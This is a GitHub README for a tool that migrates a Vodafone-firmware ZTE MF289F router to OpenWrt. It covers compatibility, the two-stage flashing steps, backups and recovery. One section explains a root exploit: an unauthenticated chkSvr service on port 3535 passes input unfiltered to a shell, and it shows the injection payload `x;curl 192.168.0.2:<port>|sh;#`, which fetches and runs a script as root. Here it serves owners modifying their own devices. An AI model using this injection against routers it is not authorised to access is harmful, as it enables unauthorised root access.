# ZTE MF289F Ver.A(T2): OpenWrt Migration Guide & Flasher

Deutsche Version: [README.de.md](README.de.md)

Software-only two-stage migration from Vodafone DE stock firmware "CR_VDFDEMF289FV1.0.0B08" on Linux 3.14.77 to permanent OpenWrt on the ZTE MF289F Ver.A(T2), without a UART adapter, soldering, or opening the case.

If you need serial recovery or run a different regional firmware, use the standard 3.3 V UART and TFTP procedure on the OpenWrt Wiki: [openwrt.org/toh/zte/mf289f](https://openwrt.org/toh/zte/mf289f).

## Compatibility

| Variant / Firmware | Status | Notes |
|---|---|---|
| Vodafone DE "CR_VDFDEMF289FV1.0.0B08" on Ver.A(T2) | **Tested** | Live-verified end-to-end on real hardware with OpenWrt 25.12.6 and 24.10.8 |
| Vodafone DE "CR_VDFDEMF289FV1.0.0B08" on Ver.A(T1) | **Untested** | OpenWrt supports T1 and T2 in the same image and the backup audit detects T1, but this software-only migration has not been run on a T1 unit yet |
| Other Vodafone DE builds such as B05, B07, or B09 | **Blocked by guard** | The tool checks `cr_version` via read-only chkSvr opcode 0xe6 first and stops safely unless it matches "CR_VDFDEMF289FV1.0.0B08" |
| Other regional builds such as Vodafone IT, Elisa, Three, or Telekom | **Unsupported** | Regional firmwares have different services and layouts; use the [OpenWrt Wiki 3.3 V UART/TFTP guide](https://openwrt.org/toh/zte/mf289f) |

You can check the hardware revision on the router's bottom label and the firmware version in the stock web interface at http://192.168.0.1. Running the connection check in mf289f-flasher is read-only and refuses to continue on any firmware other than "CR_VDFDEMF289FV1.0.0B08".

If you own a Ver.A(T1) unit on B08 or run the flasher from Windows or macOS, reporting your read-only check output or migration results in a [GitHub issue](https://github.com/synistr/zte-mf289f-openwrt/issues) helps expand verified coverage.

## Before you start

> [!CAUTION]
> Flashing router firmware can brick your device. Without a 3.3 V UART adapter you cannot recover the router yourself if a flash fails.
>
> The MTD layout on the MF289F is inverted compared to the ZTE MF286D: mtd9 holds "0:ART" Wi-Fi calibration data and mtd17 holds rootfs. If you run commands manually instead of using the flasher, never copy MF286D guides onto an MF289F. The flasher checks the partition table automatically and creates a full 20-partition backup before writing anything.

Keep in mind:

- **Internet for Step 1 only:** Complete Step 1 while your PC has Internet access so the flasher can download the official initramfs and build a custom sysupgrade image through OpenWrt Attended Sysupgrade. Steps 2 to 4 only need a direct connection to the MF289F.
- **Ethernet cable for Stage 2:** Have an Ethernet cable ready for the router's LAN port. If your PC has no Ethernet port, see the optional Buildroot Wi-Fi setup initramfs workflow in [prepare_initramfs_wifi_files.sh](scripts/prepare_initramfs_wifi_files.sh) and [build-wifi-initramfs.yml](.github/workflows/build-wifi-initramfs.yml).
- **OpenWrt version:** OpenWrt 25.12.6 is the default in mf289f-flasher, and OpenWrt 24.10.8 is selectable as a fallback.

## Quick start with mf289f-flasher

The easiest way to run the full procedure is the cross-platform Go app in [flasher/README.md](flasher/README.md). A single static binary bundles the confirmed chkSvr root exploit, offline FIT and SquashFS verification, automatic 20-partition backup and audit, the embedded router_stage1_initramfs.sh script, Stage 2 SSH flashing, and the 4-core speed fix.

You can use either the local browser interface or the guided terminal wizard, both available in English and German with the exact same Go safety gates. Stock Vodafone DE B08 requires no SSH server and no manually opened root shell.

![mf289f-flasher Web UI](assets/webui-en.png)

### Download pre-built executable

Pre-built static executables for Windows x64 and ARM64, macOS Apple Silicon and Intel, and distro-independent Linux x86_64 and ARM64 are published alongside SHA256SUMS on the [GitHub Releases](https://github.com/synistr/zte-mf289f-openwrt/releases/latest) page, or browse [all releases](https://github.com/synistr/zte-mf289f-openwrt/releases). This is the recommended way to get started.

On macOS and Linux, make the downloaded binary executable and launch it:

```bash
chmod +x mf289f-flasher-*

# Guided browser workflow (default)
./mf289f-flasher-*

# Guided terminal workflow with the same steps and safety checks
./mf289f-flasher-* wizard
```

On Windows, double-click mf289f-flasher-windows-amd64.exe, or run `.\mf289f-flasher-windows-amd64.exe wizard` in PowerShell.

### First-run notes by OS

- **Windows SmartScreen:** Because release binaries are unsigned, SmartScreen may display "Windows protected your PC". Verify SHA256SUMS first, then click **More info** and **Run anyway**.
- **Windows Defender Firewall:** Steps 2 and 3 open a short-lived local HTTP listener so the router can send back command output and partition backups. Allow access on your **Private** network when prompted. If Windows classifies the router connection as **Public**, switch the profile to **Private** or allow the prompt, otherwise the router callback will time out.
- **macOS Gatekeeper:** Downloads from GitHub carry a quarantine flag. After verifying SHA256SUMS, clear it with:
  ```bash
  xattr -d com.apple.quarantine ./mf289f-flasher-*
  ```
- **Linux firewall:** Steps 2 and 3 use short-lived ephemeral local ports for the router's HTTP callback, which strict firewalls drop silently. If ufw or firewalld is active, allow traffic from the router's stock IP during migration, for example `sudo ufw allow from 192.168.0.1`, and remove the rule afterward with `sudo ufw delete allow from 192.168.0.1`.
- **Host OS test coverage:** Live end-to-end migrations were verified from Linux. The Windows and macOS executables are cross-compiled and tested in CI from the same pure-Go codebase.

### Build from source

Requires Go 1.26 or newer:

```bash
cd flasher
CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o mf289f-flasher ./cmd/mf289f-flasher

# Guided browser workflow (default)
./mf289f-flasher

# Guided terminal workflow with the same steps and safety checks
./mf289f-flasher wizard
```

Single-step Go subcommands such as `root`, `backup`, `stage1`, `stage2`, `verify-initramfs`, `verify-sysupgrade`, and `audit-backup` are documented in [flasher/README.md](flasher/README.md).

### Prefer minimal auditable scripts?

You do not have to run the Go binary at all. The complete migration also works with four short standalone scripts totaling roughly 850 lines, using only the Python standard library, POSIX sh, and u-boot-tools:

- [verify_initramfs.sh](scripts/verify_initramfs.sh) and [verify_sysupgrade.py](scripts/verify_sysupgrade.py): offline U-Boot 2012.07 FIT and SquashFS verification.
- [mf289f_root.py](scripts/mf289f_root.py): binary-safe stock root command runner via chkSvr 0xd1 for inspecting MTD and UBI, streaming all 20 partition dumps, and triggering Stage 1.
- [router_stage1_initramfs.sh](scripts/router_stage1_initramfs.sh): on-router Stage 1 ubi0_0 flasher with read-only preflight, RAM backup, 3x MD5 read-back, and automatic rollback.

Follow [01-hardware-mtd-and-backup.md](guides/01-hardware-mtd-and-backup.md) and [02-openwrt-installation.md](guides/02-openwrt-installation.md) for the exact copy-paste manual walkthrough.

## How root access works on stock firmware

The app needs neither a router password nor an SSH server. It uses the same confirmed chkSvr path as [mf289f_root.py](scripts/mf289f_root.py):

1. On Vodafone DE B08, chkSvr listens on TCP 3535 without authentication. The app first uses read-only opcode 0xe6 to read the firmware version and continues only if the value is exactly "CR_VDFDEMF289FV1.0.0B08".
2. Handler 0xd1 inserts user input unfiltered into `dd if=/dev/mtd6 of=/var/dump.bin bs=<input> count=1` and passes the line to a shell.
3. The app sends a short payload such as `x;curl 192.168.0.2:<port>|sh;#`. The invalid `bs=x` argument forces dd to abort before opening flash or creating a dump file. The semicolon then invokes curl, while `#` comments out the appended remainder.
4. From there, curl downloads a temporary script from your PC and runs it in the chkSvr context as root with uid 0. The script returns output and its exit code in binary-safe form to a temporary HTTP listener on your PC, protected by a random token plus MD5 and SHA-256 checks. The listener closes afterward and no persistent service is installed on the router.

The technical details — request and response sizes, the 80-byte limit, and the SIGPIPE-safe Stage 1 wrapper — are documented in [02-openwrt-installation.md](guides/02-openwrt-installation.md), and the full Go implementation lives in [stockroot.go](flasher/internal/stockroot/stockroot.go).

## Verified hardware and result

| Item | Verified value |
|---|---|
| Hardware | ZTE MF289F Ver.A(T2), Qualcomm IPQ4019, 256 MiB RAM, 2 MiB SPI-NOR + 128 MiB SPI-NAND |
| Wi-Fi radios | 2.4 GHz with `bmi-board-id=20` and 5 GHz with `bmi-board-id=21` on internal IPQ4019, 2x2 MIMO |
| Internal modem | Qualcomm Snapdragon X24, USB ID 19d2:1432, `/dev/cdc-wdm0`, wwan0, `/dev/ttyUSB0` to `/dev/ttyUSB2` |
| Stock firmware | Vodafone DE "CR_VDFDEMF289FV1.0.0B08", Linux 3.14.77, U-Boot 2012.07 |
| Supported OpenWrt releases | OpenWrt 25.12.6 as the live-tested flasher default, plus OpenWrt 24.10.8 build r29233-443ec4032a on Linux 6.6.144 as a fallback |
| Final UBI layout on mtd17 | ubi0_0 kernel 3.2 MiB, ubi0_1 rootfs 5.4 MiB, ubi0_2 rootfs_data 16.4 MiB, roughly 12.6 MiB free on overlay |
| Verified features | Dual-band Wi-Fi on first boot, QMI Dual-Stack LTE, LuCI HTTPS, SSH, owut, Watchcat, 4-core IRQ/RPS tuning |

All values were tested live on a Ver.A(T2) unit.

## Migration overview

```text
1. Offline prep
   Verify official initramfs-zImage.itb
   Build and verify custom squashfs-sysupgrade.bin

2. Automatic root access and full read-only backup
   Verify CR_VDFDEMF289FV1.0.0B08 via chkSvr 0xe6, then use the confirmed 0xd1 injection
   Check /proc/mtd: mtd9 = 0:ART, mtd17 = rootfs
   Dump mtd0..mtd7 via mtdblock and mtd8..mtd19 via nanddump --bb=padbad
   Verify raw FIT magic 0xd00dfeed in stock kernel (Secure Boot OFF)

3. Stage 1: temporary OpenWrt initramfs in ubi0_0
   router_stage1_initramfs.sh updates only ubi0_0 after preflight and RAM backup
   3x MD5 read-back and automatic rollback on failure; ubi_rootfs stays untouched

4. Stage 2: permanent OpenWrt over Ethernet LAN at 192.168.1.1
   Check ath10k radios and X24 modem at /dev/cdc-wdm0
   ubirmvol /dev/ubi0 -N ubi_rootfs
   sysupgrade -T /tmp/openwrt-sysupgrade.bin
   sysupgrade -n /tmp/openwrt-sysupgrade.bin

5. Post-install
   Set root password, configure QMI LTE, enable 4-core IRQ/RPS tuning, save config backup
```

After flashing OpenWrt, the **Power** and **Network** LEDs stay solid while the **Wi-Fi** LED remains off at idle. That is normal on OpenWrt because the Wi-Fi LED blinks on data traffic.

## Troubleshooting, recovery, and support

- **Router probe or backup hangs or times out:** A host firewall, VPN, or second network adapter is likely blocking the router's temporary HTTP callback back to your PC. Disconnect any VPN, allow the callback through your firewall — on Windows allow **Private** network access, on Linux run `sudo ufw allow from 192.168.0.1` — or pass `--local-ip` with your PC's 192.168.0.x address explicitly.
- **Cannot reach 192.168.1.1 after Stage 1 reboot:** Wait 60 to 90 seconds for initramfs to boot, and make sure the Ethernet cable is plugged into the **LAN** port rather than the **WAN** port. If in doubt, move the cable to the other port on the back of the router.
- **Unsupported firmware error:** If the read-only `cr_version` check rejects your router, do not bypass it. This method is verified only on Vodafone DE "CR_VDFDEMF289FV1.0.0B08".
- **Stage 1 rolled back safely with exit code 31:** The stock kernel was restored byte-for-byte from RAM and verified, so your router is safely back on stock firmware. Inspect the router output and flash health with `./mf289f-flasher root 'ubinfo -a; dmesg | tail -n 40'` before choosing to reboot back into stock or retry.
- **Stage 1 rollback failed with exit code 32:** **Do not reboot or unplug power.**
  - Follow the on-screen recovery banner or CLI instructions to restore `/tmp/stock_kernel_backup.bin` manually via `./mf289f-flasher root` while the router is still running.
  - For live triage, collect the full `ubinfo -a`, `dmesg`, and `/proc/mtd` output alongside the partition map from [01-hardware-mtd-and-backup.md](guides/01-hardware-mtd-and-backup.md) and walk through it with a frontier coding/reasoning model, or ask via a [GitHub issue](https://github.com/synistr/zte-mf289f-openwrt/issues), the [OpenWrt Forum](https://forum.openwrt.org/), or [OpenWrt Matrix and IRC live chat](https://openwrt.org/contact).
  - Double-check every write command yourself so mtd9 stays "0:ART" and mtd17 stays "rootfs".
- **Returning to stock:** There is no automated return-to-stock path because chkSvr exists only on stock Vodafone firmware and not on OpenWrt. Because OpenWrt leaves the bootloader, calibration, MAC, config, and stock web partitions untouched, your 20-partition backup holds everything needed for a manual restore.
- **Unbricking:** If a flash fails and the router stops booting, recovery requires a 3.3 V UART adapter via the [OpenWrt Wiki serial and TFTP guide](https://openwrt.org/toh/zte/mf289f), where flashing OpenWrt directly is usually simpler than returning to stock.
- **Edge cases and help:** Open a [GitHub issue](https://github.com/synistr/zte-mf289f-openwrt/issues) with the relevant log excerpt, or ask on the [OpenWrt Forum](https://forum.openwrt.org/) or [OpenWrt Matrix and IRC live chat](https://openwrt.org/contact). Never attach mtd09.bin, mtd10.bin, or mtd12.bin, as they contain device-unique identifiers and credentials.

## Repository contents

### Guides

1. [01-hardware-mtd-and-backup.md](guides/01-hardware-mtd-and-backup.md): Hardware revision differences, complete mtd0 to mtd19 layout, full read-only backup, and offline U-Boot 2012.07 and Secure Boot checks.
2. [02-openwrt-installation.md](guides/02-openwrt-installation.md): Preparing verified images, why direct single-stage flashing from stock Linux 3.14.77 fails safely, and the two-stage installation steps.
3. [03-wifi-lte-and-post-install.md](guides/03-wifi-lte-and-post-install.md): First login, LED meanings, QMI Dual-Stack LTE setup, Wi-Fi and Multi-SSID notes, Watchcat LTE reconnect, 4-core speed tuning, and config backups.
4. [04-pitfalls-and-lessons-learned.md](guides/04-pitfalls-and-lessons-learned.md): Root causes and protections for every trap found during testing.

### Tools, scripts, and templates

| Path | Purpose |
|---|---|
| [flasher/](flasher/README.md) | Cross-platform pure-Go mf289f-flasher app with local Web UI, guided CLI wizard, automatic chkSvr root access, single-step live commands, and offline verifiers |
| [scripts/mf289f_root.py](scripts/mf289f_root.py) | Standalone binary-safe root command helper using the exact 0xd1 payload, with direct LAN mode and optional SSH relay |
| [scripts/router_stage1_initramfs.sh](scripts/router_stage1_initramfs.sh) | On-router Stage 1 ubi0_0 flasher with read-only preflight, RAM backup, 3x MD5 read-back, and automatic rollback |
| [scripts/verify_initramfs.sh](scripts/verify_initramfs.sh) | Strict offline verifier for initramfs-zImage.itb that rejects sha256 hashes and external FIT ramdisk-1 overlays, matching the Go verifier |
| [scripts/verify_sysupgrade.py](scripts/verify_sysupgrade.py) | Offline verifier for squashfs-sysupgrade.bin |
| [scripts/prepare_initramfs_wifi_files.sh](scripts/prepare_initramfs_wifi_files.sh) | Generates the Buildroot files overlay for an optional setup-Wi-Fi initramfs without FIT ramdisk-1 |
| [.github/workflows/build-wifi-initramfs.yml](.github/workflows/build-wifi-initramfs.yml) | Optional GitHub Actions workflow to build a clean setup-Wi-Fi initramfs usable directly in the Web UI or with `wizard --initramfs` |
| [templates/openwrt-25.12-addon-packages.txt](templates/openwrt-25.12-addon-packages.txt) | Add-on package list to append in OpenWrt Firmware Selector for OpenWrt 25.12.x using apk |
| [templates/openwrt-24.10.8-packages.txt](templates/openwrt-24.10.8-packages.txt) | Complete fallback package profile for OpenWrt 24.10.8 using opkg |
| [templates/99-asu-defaults.sh](templates/99-asu-defaults.sh) | Race-free first-boot Wi-Fi activation script |
| [templates/mf289f-tune-irq.sh](templates/mf289f-tune-irq.sh) | 4-core IPQ4019 IRQ and RPS tuning script, tested to lift 4CA LTE over 5 GHz Wi-Fi from ~100 Mbps to ~369 Mbps |
| [templates/lte-reconnect.sh](templates/lte-reconnect.sh) | Watchcat run script helper for clean QMI LTE reconnects |
| [.github/workflows/ci.yml](.github/workflows/ci.yml) | GitHub Actions CI for Go tests, script checks, and cross-platform builds |
| [.github/workflows/release-flasher.yml](.github/workflows/release-flasher.yml) | GitHub Actions release workflow for Windows, macOS, and Linux binaries |
| [LICENSE](LICENSE) | MIT license |

This repository is provided for educational use and for owners maintaining or migrating their own ZTE MF289F hardware.
